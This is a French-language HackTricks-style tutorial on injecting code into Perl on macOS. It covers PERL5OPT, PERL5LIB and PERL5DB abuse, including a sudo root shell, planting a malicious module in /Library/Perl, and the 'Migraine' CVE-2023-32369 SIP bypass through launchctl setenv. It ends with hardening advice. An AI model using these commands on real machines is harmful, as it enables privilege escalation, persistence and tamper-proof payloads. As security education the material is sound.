# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Injection d’applications Perl sous macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Via les variables d’environnement `PERL5OPT` et `PERL5LIB`

À l’aide de la variable d’environnement **`PERL5OPT`** , il est possible de faire exécuter des commandes arbitraires par **Perl** au démarrage de l’interpréteur (même **avant** l’analyse de la première ligne du script cible).  
Par exemple, créez ce script :

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Maintenant, **exportez la variable d’environnement** et exécutez le script **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Une autre possibilité consiste à créer un module Perl (par ex. `/tmp/pmod.pm`) :

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Utilisez ensuite les variables d’environnement pour que le module soit trouvé et chargé automatiquement :

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Autres variables d’environnement intéressantes

- **`PERL5DB`** – lorsque l’interpréteur est lancé avec l’option **`-d`** (débogueur), le contenu de `PERL5DB` est exécuté en tant que code Perl *dans* le contexte du débogueur.  
  Si vous pouvez influencer à la fois l’environnement **et** les options de ligne de commande d’un processus Perl privilégié, vous pouvez faire quelque chose comme :
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – sous Windows, cette variable détermine l’exécutable du shell que Perl utilisera lorsqu’il doit lancer un shell. Elle est mentionnée ici uniquement par souci d’exhaustivité, car elle n’est pas pertinente sous macOS.

Bien que `PERL5DB` nécessite l’option `-d`, il est courant de trouver des scripts de maintenance ou d’installation exécutés en tant que *root* avec cette option activée pour faciliter le dépannage détaillé, ce qui fait de cette variable un vecteur d’élévation de privilèges exploitable.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Via les dépendances (abus de @INC)

Il est possible d’afficher le chemin de recherche des inclusions Perl (**`@INC`**) en exécutant :

```bash
perl -e 'print join("\n", @INC)'
```

La sortie habituelle sous macOS 13/14 ressemble à ceci :

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Certains des dossiers renvoyés n’existent même pas ; cependant, **`/Library/Perl/5.30`** existe, n’est *pas* protégé par SIP et se trouve *avant* les dossiers protégés par SIP. Par conséquent, si vous pouvez écrire en tant que *root* , vous pouvez déposer un module malveillant (par ex. `File/Basename.pm`) qui sera chargé *de préférence* par tout script privilégié qui importe ce module.

> [!WARNING]
> Il faut toujours les privilèges **root** pour écrire dans `/Library/Perl`, et macOS affichera une invite **TCC** demandant au processus qui effectue l’opération d’écriture l’*accès complet au disque* .

Par exemple, si un script importe **`use File::Basename;`** , il serait possible de créer `/Library/Perl/5.30/File/Basename.pm` contenant du code contrôlé par l’attaquant.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Contournement de SIP via l’Assistant migration (CVE-2023-32369 « Migraine »)

En mai 2023, Microsoft a divulgué **CVE-2023-32369**, surnommée **Migraine**, une technique post-exploitation qui permet à un attaquant *root* de **contourner complètement la protection de l’intégrité du système (SIP)**.  
Le composant vulnérable est **`systemmigrationd`**, un démon doté du privilège **`com.apple.rootless.install.heritable`**. Tout processus enfant lancé par ce démon hérite de ce privilège et s’exécute donc **en dehors** des restrictions de SIP.<sup>[[1]](#references)</sup>

Parmi les processus enfants identifiés par les chercheurs figure l’interpréteur signé par Apple :<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Puisque Perl respecte `PERL5OPT` (et Bash, `BASH_ENV`), il suffit d’empoisonner l’*environnement* du démon pour obtenir une exécution arbitraire dans un contexte sans SIP :<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Lorsque `migrateLocalKDC` s’exécute, `/usr/bin/perl` démarre avec la variable malveillante `PERL5OPT` et exécute `/private/tmp/migraine.sh` *avant la réactivation de SIP*. Depuis ce script, vous pouvez, par exemple, copier une charge utile dans **`/System/Library/LaunchDaemons`** ou attribuer l’attribut étendu `com.apple.rootless` afin de rendre un fichier **impossible à supprimer**.

Apple a corrigé le problème dans macOS **Ventura 13.4**, **Monterey 12.6.6** et **Big Sur 11.7.7**, mais les systèmes plus anciens ou non corrigés restent vulnérables.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Recommandations de renforcement de la sécurité

1. **Effacez les variables dangereuses** – les launchdaemons ou tâches cron exécutés avec des privilèges élevés doivent démarrer dans un environnement vierge (`launchctl unsetenv PERL5OPT`, `env -i`, etc.).
2. **Évitez d’exécuter des interpréteurs en tant que root** , sauf en cas de nécessité absolue. Utilisez des binaires compilés ou abandonnez rapidement les privilèges.
3. **Fournissez les scripts avec `-T` (mode taint)** afin que Perl ignore `PERL5OPT` et les autres options dangereuses lorsque la vérification taint est activée.
4. **Maintenez macOS à jour** – « Migraine » est entièrement corrigé dans les versions actuelles.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Blog Microsoft Security – Une nouvelle vulnérabilité macOS, Migraine, pourrait contourner la protection de l’intégrité du système (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS : Partie 1 – Contournement de SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
